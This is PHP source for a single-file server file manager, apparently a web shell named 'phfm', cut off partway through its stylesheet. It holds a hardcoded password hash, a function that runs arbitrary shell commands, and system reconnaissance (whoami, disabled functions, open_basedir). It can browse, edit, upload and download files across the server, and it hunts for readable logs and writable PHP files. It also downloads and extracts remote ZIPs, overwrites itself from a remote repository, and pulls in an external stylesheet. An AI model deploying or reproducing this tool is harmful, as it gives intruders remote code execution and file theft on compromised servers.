<?php
ini_set('display_errors', 1);
ini_set('display_startup_errors', 1);
error_reporting(E_ALL);

// Set default timezone if not configured in php.ini (prevents date() warnings)
if (function_exists('date_default_timezone_set')) {
    $tz = @ini_get('date.timezone');
    @date_default_timezone_set($tz ? $tz : 'UTC');
}
$GLOBALS['phfm_warns'] = [];
set_error_handler(function($no, $str, $file, $line){ if(!(error_reporting() & $no)) return false; $GLOBALS['phfm_warns'][] = "$str (line $line)"; return true; });

// Constant-time string comparison fallback for PHP < 5.6
// hash_equals() was introduced in PHP 5.6 to prevent timing attacks
if (!function_exists('hash_equals')) {
    function hash_equals($a, $b) {
        // Use PHP's hash function for timing-safe comparison if available
        if (function_exists('hash')) {
            $len = min(strlen($a), strlen($b));
            $a = substr($a, 0, $len);
            $b = substr($b, 0, $len);
            $x = 0;
            for ($i = 0; $i < $len; $i++) {
                $x |= ord($a[$i]) ^ ord($b[$i]);
            }
            return $x === 0;
        }
        // Last resort: regular comparison (not timing-safe)
        return strcmp($a, $b) === 0;
    }
}

if (session_status() === PHP_SESSION_NONE) {
    @session_start();
}
define("PASSWORD_HASH", hash('sha256', 'emre'));

// Input validation helpers
function sanitize_path($p) {
    $p = str_replace(["\0", "../", "..\\"], "", (string)$p);
    return basename(strip_tags($p));
}

function ensure_csrf_token() {
    if (empty($_SESSION['csrf_token'])) {
        if (function_exists('random_bytes')) {
            $_SESSION['csrf_token'] = bin2hex(random_bytes(32));
        } elseif (function_exists('openssl_random_pseudo_bytes')) {
            $_SESSION['csrf_token'] = bin2hex(openssl_random_pseudo_bytes(32));
        } else {
            $_SESSION['csrf_token'] = hash('sha256', uniqid(mt_rand(), true));
        }
    }
    return $_SESSION['csrf_token'];
}

function validate_token() {
    $token = ensure_csrf_token();
    return isset($_POST['csrf_token']) && hash_equals($token, (string)$_POST['csrf_token']);
}

function csrf_token_field() {
    $token = htmlspecialchars(ensure_csrf_token(), ENT_QUOTES, 'UTF-8');
    return "<input type='hidden' name='csrf_token' value='" . $token . "'>";
}

function X($o){ return isset($o); }
function Y($t){ die($t); }
function A($n){ return isset($_SESSION[$n]) ? $_SESSION[$n] : 0; }
function B($n,$v){ $_SESSION[$n]=$v; }
function C($n){ return isset($_POST[$n]) ? $_POST[$n] : 0; }
function D($n){ return isset($_GET[$n]) ? $_GET[$n] : 0; }
function E($t,$n,$v="",$s=""){ return in_array($t,["text","password","submit","file"]) ? "<input type='$t' name='$n' value='$v' style='$s'/>" : "<$t name='$n' style='$s'>$v</$t>"; }
function F($m,$i,$x=""){
    $enc = $x ? " enctype='$x'" : "";
    $f="<form method='$m'$enc>";
    $f.=csrf_token_field();
    foreach($i as $k=>$v){
        if(is_array($v)){
            $f.=E($k, $v[0], isset($v[1])?$v[1]:"", isset($v[2])?$v[2]:"");
        } else {
            $f.=E($k, $v);
        }
    }
    return $f."</form>";
}
function G($t,$b){ $h=""; foreach($t as $x){ $h.="<th>$x</th>"; } $d=""; foreach($b as $r){ $d.="<tr>"; foreach($r as $z){ $d.="<td>$z</td>"; } $d.="</tr>"; } return "<div class='tbl-wrap'><table><thead><tr>$h</tr></thead><tbody>$d</tbody></table></div>"; }
function H($l,$x,$t=""){ return "<a href='$l' target='$t'>$x</a> "; }
function I(){
    if(A("login")) return 1;
    if(!C("login")) return 0;
    if(!hash_equals(PASSWORD_HASH, hash('sha256', (string)C("pass")))) return 0;
    if(session_status() === PHP_SESSION_ACTIVE) @session_regenerate_id(true);
    B("login",1);
    return 1;
}
function J(){ return D("path") ? D("path") : __DIR__; }
function K($b){ $l=["B","K","M","G","T","P"]; for($i=0; $b>=1024 && $i<count($l)-1; $b/=1024,$i++); return round($b,2)." ".$l[$i]; }
function L($p){ $t = @filemtime($p); if($t === false) $t = @filemtime(@readlink($p) ?: $p); return $t ? date("M d Y H:i:s", $t) : "--"; }
function perm_info($p){
    $perm = @fileperms($p); $oct = $perm !== false ? substr(sprintf('%o', $perm), -4) : '----';
    $uid = @fileowner($p); $gid = @filegroup($p);
    $u = ($uid !== false && function_exists('posix_getpwuid') && ($pw = @posix_getpwuid($uid))) ? $pw['name'] : ($uid !== false ? $uid : '?');
    $g = ($gid !== false && function_exists('posix_getgrgid') && ($gr = @posix_getgrgid($gid))) ? $gr['name'] : ($gid !== false ? $gid : '?');
    $r = @is_readable($p); $w = @is_writable($p);
    $cls = !$r ? 'perm-no' : ($w ? 'perm-rw' : 'perm-ro'); $lbl = !$r ? 'Unreadable' : ($w ? 'Writable' : 'Read-only');
    return "<span class='perm $cls' title='Owner: ".htmlspecialchars("$u:$g | Perms: $oct ($lbl)", ENT_QUOTES, 'UTF-8')."'>$oct</span>";
}
function M($d){ if(!is_file($d)) return 0; header("Content-Type: application/octet-stream"); header("Content-Transfer-Encoding: Binary"); header('Content-disposition: attachment;filename="'.basename($d).'"'); header("Content-Length: ".filesize($d)); return readfile($d); }
function N($d){ if(is_link($d)) return unlink($d); if(is_file($d)) return unlink($d); if(is_dir($d)) return rmdir($d); return 0; }
function O($e){ if(is_file($e)){ return F("POST",["textarea"=>["edit", htmlentities(file_get_contents($e)), "width:100%; height:70%"], "submit"=>["save","Save"]]); } return 0; }
function P($p,$s){ return is_file($p) ? file_put_contents($p, html_entity_decode($s)) !== false : 0; }
function Q($p){ return is_file($p) ? htmlentities(file_get_contents($p)) : 0; }
function R($p,$n){ return !is_file($p."/".$n) ? file_put_contents($p."/".$n,"") !== false : 0; }
function S($p,$n){ return !is_dir($p."/".$n) ? mkdir($p."/".$n) : 0; }
function T($p,$f){ $n=basename($f["name"]); if(!is_file($p."/".$n) && move_uploaded_file($f["tmp_name"],$p."/".$n)) return 1; return 0; }
function U($p){ if($p===""||$p==="/") return "/"; $parent = dirname($p); return ($parent===""||$parent===".") ? "/" : $parent; }
function V(){ $r=""; if(stripos(PHP_OS, "WIN")===0){ foreach(range('C','Z') as $d){ if(@is_dir($d.":\\")) $r.=H("?path=$d:\\", $d.":\\"); } } return $r; }
function SL($dir, $target, $link){ if($dir=="" || $target=="" || $link=="") return 0; $lp = rtrim($dir,"/\\")."/".$link; if(file_exists($lp) || is_link($lp)) return 0; return @symlink($target, $lp) ? 1 : 0; }
function render_breadcrumb($dir){
    $norm = str_replace("\\", "/", $dir); $parts = explode("/", trim($norm, "/")); $isWin = preg_match('/^[A-Za-z]:/', $norm); $out = "<div class='crumb'>";
    if(!$isWin){ $out .= "<a href='?path=".urlencode("/")."'>/</a>"; $acc = ""; }
    else { $drive = array_shift($parts); $acc = $drive."/"; $out .= "<a href='?path=".urlencode($drive."\\")."'>".htmlspecialchars($drive."\\", ENT_QUOTES, 'UTF-8')."</a>"; }
    foreach($parts as $seg){ if($seg === "") continue; $acc .= ($acc === "" || substr($acc, -1) === "/" ? "" : "/").$seg; $target = $isWin ? str_replace("/", "\\", $acc) : "/".ltrim($acc, "/"); $out .= "<span class='sep'>/</span><a href='?path=".urlencode($target)."'>".htmlspecialchars($seg, ENT_QUOTES, 'UTF-8')."</a>"; }
    $ob = trim((string)ini_get('open_basedir'));
    if($ob !== ''){ $out .= "<span class='ob-nav'><span class='muted'>Allowed:</span>"; foreach(array_filter(explode(PATH_SEPARATOR, $ob)) as $bp){ $out .= "<a href='?path=".urlencode($bp)."'>".htmlspecialchars($bp, ENT_QUOTES, 'UTF-8')."</a>"; } $out .= "</span>"; }
    return $out . "</div>";
}
function W(){
    $dir = J();
    $items = @scandir($dir);
    if($items === false) return "<div class='card'><p style='color:#f87171;margin:0'>Cannot open directory</p></div>";
    $dirs = [];
    $files = [];
    foreach($items as $item){
        if($item === "." || $item === "..") continue;
        $full = rtrim($dir, "/\\") . DIRECTORY_SEPARATOR . $item;
        if(is_dir($full)) $dirs[] = $item;
        else $files[] = $item;
    }
    natcasesort($dirs);
    natcasesort($files);
    $sorted = array_merge($dirs, $files);
    $rows = [];
    $up = U($dir);
    if($up !== $dir) $rows[] = ["<span class='ico'>&#x2B06;</span> ".H("?path=".urlencode($up), "<span class='dir-name'>..</span>"), "<span class='badge badge-up'>UP</span>", "<span class='muted'>--</span>", "<span class='muted'>--</span>", ""];
    $encDir = urlencode($dir);
    foreach($sorted as $item){
        $full = rtrim($dir, "/\\") . DIRECTORY_SEPARATOR . $item;
        $isDir = is_dir($full);
        $isLink = is_link($full);
        $encItem = urlencode($item);
        $encFull = urlencode($full);
        $safeName = htmlspecialchars($item, ENT_QUOTES, 'UTF-8');
        $ico = $isLink ? "&#x1F517;" : ($isDir ? "&#x1F4C1;" : "&#x1F4C4;");
        $cls = $isDir ? "dir-name" : "file-name";
        $nameHref = $isDir ? "?path=" . $encFull : "?preview=" . $encItem . "&path=" . $encDir;
        $nameLink = "<span class='ico'>{$ico}</span> " . H($nameHref, "<span class='{$cls}'>{$safeName}</span>");
        $size = $isDir
            ? "<span class='badge badge-dir'>DIR</span> <a href='?dirsize=" . $encItem . "&path=" . $encDir . "' class='dir-size'>Calc</a>"
            : "<span class='muted'>" . K((int)@filesize($full)) . "</span>";
        $mod = "<span class='muted'>" . L($full) . "</span>";
        $editBtn = @is_writable($full) ? H("?edit=" . $encItem . "&path=" . $encDir, "Edit") : "<a href='#' class='btn-dis' title='No write permission'>Edit</a> ";
        $actions = H("?zip=" . $encItem . "&path=" . $encDir, "Zip")
            . ($isDir ? "" : H("?preview=" . $encItem . "&path=" . $encDir, "View") . $editBtn . H("?download=" . $encItem . "&path=" . $encDir, "DL"))
            . H("?delete=" . $encItem . "&path=" . $encDir, "Del");
        $rows[] = [$nameLink, $size, perm_info($full), $mod, $actions];
    }
    $summary = "<div class='dir-head'><span>" . count($dirs) . " folders, " . count($files) . " files</span></div>";
    return $summary . G(["Name", "Size", "Perms", "Modified", "Actions"], $rows);
}
function ZIP($fullPath){ if(!class_exists('ZipArchive') || !file_exists($fullPath)) return false;
    $tmpZip = sys_get_temp_dir().'/phfm_zip.zip'; $zip = new ZipArchive();
    if($zip->open($tmpZip, ZipArchive::CREATE | ZipArchive::OVERWRITE) !== true) return false;
    $baseName = basename(rtrim($fullPath, "/\\"));
    if(is_file($fullPath)){ $zip->addFile($fullPath, $baseName); }
    elseif(is_dir($fullPath)){
        $dirName = $baseName ? $baseName : basename($fullPath);
        $files = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($fullPath, RecursiveDirectoryIterator::SKIP_DOTS), RecursiveIteratorIterator::LEAVES_ONLY);
        foreach($files as $file){
            if($file->isDir()) continue;
            $relPath = substr($file->getPathname(), strlen(rtrim($fullPath, "/\\")) + 1);
            $zip->addFile($file->getPathname(), $dirName . "/" . str_replace("\\", "/", $relPath));
        }
    }
    $zip->close(); if(!is_file($tmpZip)) return false;
    header("Content-Type: application/zip"); header("Content-Transfer-Encoding: Binary");
    header('Content-Disposition: attachment; filename="'.$baseName.'.zip"'); header("Content-Length: ".filesize($tmpZip));
    readfile($tmpZip); @unlink($tmpZip); exit();
}
function RUN($cmd, $cwd = null, $timeout = 15){
    if($cmd === "" || $cmd === null) return ["out"=>"", "err"=>"empty command", "code"=>-1, "time"=>0];
    $cwd = ($cwd && is_dir($cwd)) ? $cwd : J();
    $t0 = microtime(true);
    if(function_exists('proc_open')){
        $p = @proc_open($cmd, [0=>['pipe','r'], 1=>['pipe','w'], 2=>['pipe','w']], $pipes, $cwd);
        if(is_resource($p)){
            fclose($pipes[0]);
            $out = stream_get_contents($pipes[1]); fclose($pipes[1]);
            $err = stream_get_contents($pipes[2]); fclose($pipes[2]);
            $code = proc_close($p);
            return ["out"=>trim((string)$out), "err"=>trim((string)$err), "code"=>(int)$code, "time"=>round(microtime(true)-$t0, 3)];
        }
    }
    $output = function_exists('shell_exec') ? (string)@shell_exec("cd " . escapeshellarg($cwd) . " && " . $cmd . " 2>&1") : "shell disabled";
    return ["out"=>trim($output), "err"=>"", "code"=>0, "time"=>round(microtime(true)-$t0, 3)];
}
function is_ajax(){ return D("ajax") || C("ajax") || (isset($_SERVER['HTTP_X_REQUESTED_WITH']) && strtolower($_SERVER['HTTP_X_REQUESTED_WITH']) === 'xmlhttprequest'); }
function fetch_url($url){
    if(function_exists('curl_init')){ $ch = curl_init($url); curl_setopt_array($ch, [CURLOPT_RETURNTRANSFER=>true, CURLOPT_FOLLOWLOCATION=>true, CURLOPT_TIMEOUT=>15, CURLOPT_USERAGENT=>'phfm-updater/1.0']); $data = curl_exec($ch); $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE); curl_close($ch); if($data !== false && $code >= 200 && $code < 300) return $data; }
    if(ini_get('allow_url_fopen')){ $data = @file_get_contents($url, false, stream_context_create(['http'=>['timeout'=>15,'header'=>"User-Agent: phfm-updater/1.0\r\n"]])); if($data !== false) return $data; }
    return false;
}
function self_update(){
    $selfName = basename(__FILE__); $remoteName = ($selfName === 'pfm.php' || $selfName === 'phfm.php') ? $selfName : 'phfm.php';
    $data = fetch_url("https://raw.githubusercontent.com/cdprf/php-file-manager/main/" . $remoteName);
    if($data === false || strlen($data) < 500 || strpos(ltrim($data), '<?php') !== 0) return [false, "Update failed: invalid or empty response"];
    $tmp = sys_get_temp_dir()."/phfm_upd_".uniqid().".php";
    if(@file_put_contents($tmp, $data) === false) return [false, "Update failed: cannot write temp file"];
    if(hash_file('sha256', $tmp) === hash_file('sha256', __FILE__)){ @unlink($tmp); return [true, "Already up to date"]; }
    if(!@copy($tmp, __FILE__)){ @unlink($tmp); return [false, "Update failed: cannot overwrite ".$selfName]; }
    @unlink($tmp); return [true, "Updated successfully from GitHub (".$remoteName.")"];
}
function dl_manage($url, $file = null){
    if(!class_exists('ZipArchive')) return [false, "ZipArchive not available"];
    $rmTmp = false;
    if($file && !empty($file['tmp_name']) && is_uploaded_file($file['tmp_name'])){ $tmp = $file['tmp_name']; }
    else {
        $url = trim((string)$url); if(!filter_var($url, FILTER_VALIDATE_URL) || !preg_match('#^https?://#i', $url)) return [false, "Provide a ZIP file or valid URL"];
        $data = fetch_url($url); if($data === false || strlen($data) < 22) return [false, "Download failed"];
        $tmp = sys_get_temp_dir()."/phfm_dlm_".uniqid().".zip"; $rmTmp = true; if(@file_put_contents($tmp, $data) === false) return [false, "Cannot write temp zip"];
    }
    $dest = __DIR__."/manage"; if(!is_dir($dest) && !@mkdir($dest, 0755, true)){ if($rmTmp) @unlink($tmp); return [false, "Cannot create manage dir"]; }
    $zip = new ZipArchive(); if($zip->open($tmp) !== true){ if($rmTmp) @unlink($tmp); return [false, "Invalid ZIP archive"]; }
    $cnt = $zip->numFiles; $ok = $zip->extractTo($dest); $zip->close(); if($rmTmp) @unlink($tmp);
    return $ok ? [true, "Extracted $cnt item(s) to /manage"] : [false, "Extract failed"];
}
function dir_size($path){
    if(!is_dir($path)) return false;
    $bytes = 0;
    try{
        $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($path, RecursiveDirectoryIterator::SKIP_DOTS), RecursiveIteratorIterator::LEAVES_ONLY, RecursiveIteratorIterator::CATCH_GET_CHILD);
        foreach($it as $f){ if(!$f->isLink() && $f->isFile()) $bytes += $f->getSize(); }
    }catch(Exception $e){ return false; }
    return K($bytes);
}
function preview_file($path){
    if(!is_file($path)) return [false, "File not found", ""];
    $name = basename($path); $ext = strtolower(pathinfo($name, PATHINFO_EXTENSION));
    if(in_array($ext, ['png','jpg','jpeg','gif','webp','svg'])){
        $mime = $ext === 'svg' ? 'image/svg+xml' : ($ext === 'jpg' ? 'image/jpeg' : 'image/'.$ext);
        $raw = @file_get_contents($path, false, null, 0, 2097152);
        return $raw === false ? [false, "Cannot read file", ""] : [true, $name, "<img src='data:".$mime.";base64,".base64_encode($raw)."' style='max-width:100%;max-height:70vh;border-radius:6px'/>"];
    }
    $raw = @file_get_contents($path, false, null, 0, 524288);
    if($raw === false) return [false, "Cannot read file", ""];
    $note = filesize($path) > 524288 ? "<div class='muted' style='margin-bottom:6px'>Showing first 512 KB</div>" : "";
    return [true, $name, $note."<pre style='max-height:70vh;margin:0'>".htmlspecialchars($raw, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8')."</pre>"];
}
function list_readable_logs($base = '/var/log'){
    if(!is_dir($base) || !is_readable($base)) return [false, $base." is not readable", ""];
    $rows = [];
    try{
        $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($base, RecursiveDirectoryIterator::SKIP_DOTS), RecursiveIteratorIterator::LEAVES_ONLY, RecursiveIteratorIterator::CATCH_GET_CHILD);
        foreach($it as $f){ if(!$f->isFile() || !$f->isReadable()) continue; $p = $f->getPathname(); $rows[] = [htmlspecialchars($p, ENT_QUOTES, 'UTF-8'), K((int)$f->getSize()), L($p), H("?preview=".urlencode(basename($p))."&path=".urlencode(dirname($p)), "View").H("?download=".urlencode(basename($p))."&path=".urlencode(dirname($p)), "DL")]; if(count($rows) >= 500) break; }
    }catch(Exception $e){ return [false, "Error scanning ".$base, ""]; }
    if(!$rows) return [true, "No readable files in ".$base, "<div class='card'><p class='muted' style='margin:0'>No readable files found in ".htmlspecialchars($base)."</p></div>"];
    return [true, "Found ".count($rows)." readable files", "<div class='card'><h3>Readable Logs (".count($rows).")</h3>".G(["Path","Size","Modified","Actions"], $rows)."</div>"];
}
function find_writable($base){
    $ob = trim((string)ini_get('open_basedir')); $obDirs = $ob !== '' ? array_values(array_filter(explode(PATH_SEPARATOR, $ob))) : [];
    $base = $base ?: J(); $targets = ($base === '__ob__' && $obDirs) ? $obDirs : [$base]; $exts = ['php','phtml','php5','php7','phar']; $rows = [];
    foreach($targets as $dir){
        if(!is_dir($dir) || !is_readable($dir)) continue;
        try{ $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($dir, RecursiveDirectoryIterator::SKIP_DOTS), RecursiveIteratorIterator::LEAVES_ONLY, RecursiveIteratorIterator::CATCH_GET_CHILD);
            foreach($it as $f){ if(!$f->isFile()) continue; $p = $f->getPathname(); if(!in_array(strtolower(pathinfo($p, PATHINFO_EXTENSION)), $exts) || !@is_writable($p)) continue; $ep = htmlspecialchars($p, ENT_QUOTES, 'UTF-8'); $bn = urlencode(basename($p)); $dn = urlencode(dirname($p)); $rows[] = [H("?preview=$bn&path=$dn", $ep), perm_info($p), K((int)$f->getSize()), L($p), H("?preview=$bn&path=$dn", "View").H("?edit=$bn&path=$dn", "Edit").H("?download=$bn&path=$dn", "DL")]; if(count($rows) >= 500) break 2; }
        }catch(Exception $e){}
    }
    $obBtns = "<div class='row' style='margin-bottom:10px'><button type='button' class='phfm-fwgo' data-dir='".htmlspecialchars(J(),ENT_QUOTES,'UTF-8')."' style='background:#334155;padding:5px 10px;font-size:12px'>Current Dir</button>";
    if($obDirs){ $obBtns .= "<button type='button' class='phfm-fwgo' data-dir='__ob__' style='background:#065f46;padding:5px 10px;font-size:12px'>All open_basedir</button>"; foreach($obDirs as $d) $obBtns .= "<button type='button' class='phfm-fwgo' data-dir='".htmlspecialchars($d,ENT_QUOTES,'UTF-8')."' style='background:#1e3a8a;padding:5px 10px;font-size:12px'>".htmlspecialchars($d,ENT_QUOTES,'UTF-8')."</button>"; }
    $frm = $obBtns."</div><form id='phfm-fwform' method='GET' style='margin-bottom:12px'><input type='text' name='scandir' value='".htmlspecialchars($base,ENT_QUOTES,'UTF-8')."' placeholder='Directory or __ob__'/><input type='submit' value='Scan'/></form>";
    return [true, "Found ".count($rows)." writable PHP files", "<div class='card'><h3>Writable PHP Files (".count($rows).")</h3>".$frm.($rows ? G(["Path","Perms","Size","Modified","Actions"], $rows) : "<p class='muted' style='margin:0'>No writable PHP files found.</p>")."</div>"];
}
function find_shells($base){
    $base = $base ?: J();
    if(!is_dir($base) || !is_readable($base)) return [false, $base." is not readable", ""];
    $self = realpath(__FILE__);
    $pat = '/\b(eval|exec|shell_exec|system|passthru|proc_open|popen|assert|create_function|base64_decode|gzinflate|str_rot13)\s*\(/i';
    $exts = ['php','phtml','php5','php7','phar']; $rows = [];
    try{
        $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($base, RecursiveDirectoryIterator::SKIP_DOTS), RecursiveIteratorIterator::LEAVES_ONLY, RecursiveIteratorIterator::CATCH_GET_CHILD);
        foreach($it as $f){
            if(!$f->isFile() || !$f->isReadable()) continue;
            $p = $f->getPathname();
            if($self && realpath($p) === $self) continue;
            if(!in_array(strtolower(pathinfo($p, PATHINFO_EXTENSION)), $exts)) continue;
            $c = @file_get_contents($p, false, null, 0, 1048576);
            if($c !== false && preg_match_all($pat, $c, $m)){
                $hits = implode(', ', array_unique(array_map('strtolower', $m[1])));
                $ep = htmlspecialchars($p, ENT_QUOTES, 'UTF-8');
                $cb = "<input type='checkbox' name='files[]' value='$ep' checked/>";
                $vw = H("?preview=".urlencode(basename($p))."&path=".urlencode(dirname($p)), $ep); $fx = "<a href='#fix' class='phfm-fix1' data-file='$ep' style='color:#f87171;border-color:#7f1d1d'>Fix</a>";
                $rows[] = [$cb, $vw, "<span style='color:#f87171'>".htmlspecialchars($hits, ENT_QUOTES, 'UTF-8')."</span>", K((int)$f->getSize()), L($p), $fx];
                if(count($rows) >= 500) break;
            }
        }
    }catch(Exception $e){ return [false, "Error scanning ".$base, ""]; }
    $frm = "<form id='phfm-fsform' method='GET' style='margin-bottom:12px'><input type='text' name='scandir' value='".htmlspecialchars($base, ENT_QUOTES, 'UTF-8')."' placeholder='Directory to scan'/><input type='submit' value='Scan'/></form>";
    $body = $rows ? "<form id='phfm-fsact' method='POST'>".csrf_token_field().G(["","Path","Matches","Size","Modified",""], $rows)."<div class='row' style='margin-top:12px'><button type='submit' name='fixshells' value='1' style='background:#dc2626'>Fix</button><button type='submit' name='dlshells' value='1' style='background:#059669'>Download</button></div></form>" : "<p class='muted' style='margin:0'>No suspicious PHP files found.</p>";
    return [true, "Found ".count($rows)." suspicious files", "<div class='card'><h3>Find Shells (".count($rows).")</h3>".$frm.$body."</div>"];
}
function fix_shells($files){
    if(!is_array($files) || !$files) return [false, "No files selected"];
    $self = realpath(__FILE__); $fixed = 0; $pat = '/\b(eval|exec|shell_exec|system|passthru|proc_open|popen|assert|create_function)\s*\(/i';
    foreach($files as $p){
        if(!is_string($p) || !is_file($p) || !is_writable($p) || ($self && realpath($p) === $self)) continue;
        $c = @file_get_contents($p);
        if($c === false) continue;
        $nc = preg_replace($pat, 'false && $1(', $c, -1, $cnt);
        if($cnt > 0 && @file_put_contents($p, $nc) !== false) $fixed++;
    }
    return [$fixed > 0, $fixed > 0 ? "Fixed $fixed file(s)" : "No files could be fixed"];
}
function download_shells($files){
    $valid = array_values(array_filter((array)$files, function($p){ return is_string($p) && is_file($p); }));
    if(!$valid) return false;
    if(count($valid) === 1){ M($valid[0]); exit(); }
    if(!class_exists('ZipArchive')) return false;
    $tmp = sys_get_temp_dir().'/phfm_shells_'.uniqid().'.zip'; $zip = new ZipArchive();
    if($zip->open($tmp, ZipArchive::CREATE | ZipArchive::OVERWRITE) !== true) return false;
    foreach($valid as $i => $p) $zip->addFile($p, ($i+1).'_'.basename($p));
    $zip->close();
    header("Content-Type: application/zip"); header("Content-Transfer-Encoding: Binary");
    header('Content-Disposition: attachment; filename="shells_found.zip"'); header("Content-Length: ".filesize($tmp));
    readfile($tmp); @unlink($tmp); exit();
}
function sys_info(){
    $who = function_exists('shell_exec') ? trim((string)@shell_exec('whoami')) : '';
    if($who === '' && function_exists('posix_geteuid') && function_exists('posix_getpwuid')){ $pw = @posix_getpwuid(posix_geteuid()); $who = isset($pw['name']) ? $pw['name'] : ''; }
    if($who === '') $who = @get_current_user() ?: '--';
    $uid = function_exists('posix_getuid') ? posix_getuid().'/'.posix_getgid() : @getmyuid().'/'.@getmygid();
    $dir = J(); $df = @disk_free_space($dir); $dt = @disk_total_space($dir);
    $disk = ($df !== false && $dt !== false) ? K($df).' / '.K($dt) : '--';
    $rows = [
        ['User (whoami)', $who.' (uid/gid: '.$uid.')'], ['Hostname', @gethostname() ?: '--'], ['OS / Kernel', @php_uname() ?: PHP_OS], ['PHP Version', PHP_VERSION],
        ['Server', isset($_SERVER['SERVER_SOFTWARE']) ? $_SERVER['SERVER_SOFTWARE'] : '--'], ['Server IP', isset($_SERVER['SERVER_ADDR']) ? $_SERVER['SERVER_ADDR'] : @gethostbyname(@gethostname() ?: 'localhost')],
        ['Document Root', isset($_SERVER['DOCUMENT_ROOT']) ? $_SERVER['DOCUMENT_ROOT'] : '--'], ['Disk Free / Total', $disk],
        ['Extensions', 'ZipArchive: '.(class_exists('ZipArchive')?'yes':'no').' | cURL: '.(function_exists('curl_init')?'yes':'no')],
        ['open_basedir', ini_get('open_basedir') ?: 'none'], ['disable_functions', ini_get('disable_functions') ?: 'none'],
    ];
    $h = "<div class='card'><h3>System Info</h3><table><tbody>";
    foreach($rows as $r) $h .= "<tr><td style='width:180px;color:#94a3b8'>".htmlspecialchars($r[0], ENT_QUOTES, 'UTF-8')."</td><td>".htmlspecialchars((string)$r[1], ENT_QUOTES, 'UTF-8')."</td></tr>";
    return $h."</tbody></table></div>";
}
function respond($ok, $msg, $extra = []){
    if(!empty($GLOBALS['phfm_warns'])) $extra['warns'] = $GLOBALS['phfm_warns'];
    if(is_ajax()){
        header("Content-Type: application/json; charset=UTF-8");
        echo json_encode(array_merge(["ok" => (bool)$ok, "msg" => (string)$msg], $extra));
        exit();
    }
    Y($msg);
}
function render_css(){
    return "<link rel='stylesheet' href='https://ipmoz.com/static/ipmoz.css'><style>*{box-sizing:border-box}:focus-visible{outline:2px solid #38bdf8;outline-offset:2px}body{margin:0;padding:24px;background:#0f172a;color:#e2e8f0;font-family:Inter,'Segoe UI',system-ui,-apple-system,sans-serif;font-size:14px;line-height:1.55;-webkit-font-smoothing:antialiased}.wrap{max-width:1160px;margin:0 auto}.card{background:#1e293b;border:1px solid #334155;border-radius:10px;padding:16px;margin-bottom:16px;box-shadow:0 4px 16px rgba(0,0,0,.25)}.login-box{max-width:360px;margin:80px auto;background:#1e293b;border:1px solid #334155;border-radius:12px;padding:24px;box-shadow:0 10px 30px rgba(0,0,0,.35)}.login-box h3,h3{margin:0 0 12px;font-size:15px;font-weight:600;color:#f8fafc;letter-spacing:-.01em}.grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(260px,1fr));gap:12px}form,.row{display:flex;gap:8px;flex-wrap:wrap;align-items:center;margin:0}input[type=text],input[type=password],input[type=number],input[type=file],textarea{background:#0f172a;color:#f1f5f9;border:1px solid #475569;border-radius:7px;padding:8px 12px;font-family:'JetBrains Mono',ui-monospace,'Cascadia Code',Consolas,monospace;font-size:13px;outline:none;transition:border-color .15s}input:focus,textarea:focus{border-color:#38bdf8}input[type=text],input[type=password]{flex:1;min-width:140px}input[type=submit],button{background:#2563eb;color:#fff;border:none;border-radius:7px;padding:8px 15px;font-weight:600;cursor:pointer;font-size:13px;letter-spacing:.01em;transition:background .15s,transform .08s}input[type=submit]:hover,button:hover{background:#1d4ed8}input[type=submit]:active,button:active{transform:scale(.98)}a{color:#38bdf8;text-decoration:none}a:hover{text-decoration:underline}.nav{display:flex;justify-content:space-between;gap:8px;flex-wrap:wrap;align-items:center;margin-bottom:14px}.nav-grp{display:flex;gap:6px;flex-wrap:wrap;align-items:center}.nav a{display:inline-flex;align-items:center;gap:5px;background:#1e293b;border:1px solid #334155;padding:7px 12px;border-radius:7px;font-size:12.5px;font-weight:500;color:#e2e8f0;font-family:'JetBrains Mono',ui-monospace,Consolas,monospace;transition:all .15s}.nav a:hover,.crumb a:hover{background:#334155;border-color:#475569;color:#fff;text-decoration:none}.nav a[data-mform]{border-color:#1e40af;background:#172554;color:#93c5fd}.nav a[data-mform]:hover{background:#1e3a8a;color:#fff}.nav a[data-mform='dlmanage']{border-color:#065f46;background:#064e3b;color:#6ee7b7}.nav a[href*='?findshells=']{border-color:#7f1d1d;background:#450a0a;color:#fca5a5}.crumb{display:flex;gap:4px;flex-wrap:wrap;align-items:center;margin-bottom:12px;background:#1e293b;border:1px solid #334155;border-radius:8px;padding:8px 12px;font-family:'JetBrains Mono',ui-monospace,Consolas,monospace;font-size:13px}.crumb a{padding:3px 7px;border-radius:5px;color:#cbd5e1}.crumb .sep{color:#64748b}.ob-nav{margin-left:auto;display:flex;gap:4px;flex-wrap:wrap;align-items:center;font-size:12px}.ob-nav a{background:#0f172a;border:1px solid #334155;color:#38bdf8}.tbl-wrap{overflow-x:auto;border:1px solid #334155;border-radius:10px;background:#1e293b}table{width:100%;border-collapse:collapse;font-family:'JetBrains Mono',ui-monospace,Consolas,monospace;font-size:13px;font-variant-numeric:tabular-nums}thead th{background:#0f172a;color:#94a3b8;text-align:left;padding:10px 14px;border-bottom:1px solid #334155;font-weight:600;font-size:11.5px;text-transform:uppercase;letter-spacing:.05em}tbody td{padding:9px 14px;border-bottom:1px solid #263244}tbody tr:last-child td{border-bottom:none}tbody tr:hover{background:#263244}tbody td:last-child a{display:inline-block;padding:4px 10px;border-radius:6px;background:#0f172a;border:1px solid #334155;margin-right:4px;font-size:12px;color:#cbd5e1;transition:all .12s}tbody td:last-child a:hover{background:#334155;color:#fff;text-decoration:none}tbody td:last-child a[href*='?delete='],tbody td:last-child a.phfm-fix1{color:#f87171;border-color:#7f1d1d}tbody td:last-child a[href*='?delete=']:hover,tbody td:last-child a.phfm-fix1:hover{background:#7f1d1d;color:#fff}.dir-head{display:flex;justify-content:space-between;margin:0 0 8px;color:#94a3b8;font-size:12px;font-family:'JetBrains Mono',ui-monospace,Consolas,monospace}.ico{display:inline-block;width:18px;text-align:center}.dir-name{color:#f8fafc;font-weight:600}.file-name{color:#cbd5e1}.muted{color:#94a3b8}.badge{display:inline-block;padding:2px 8px;border-radius:999px;font-size:11px;font-weight:600}.badge-dir{background:#172554;color:#60a5fa;border:1px solid #1e40af}.badge-up{background:#1e293b;color:#cbd5e1;border:1px solid 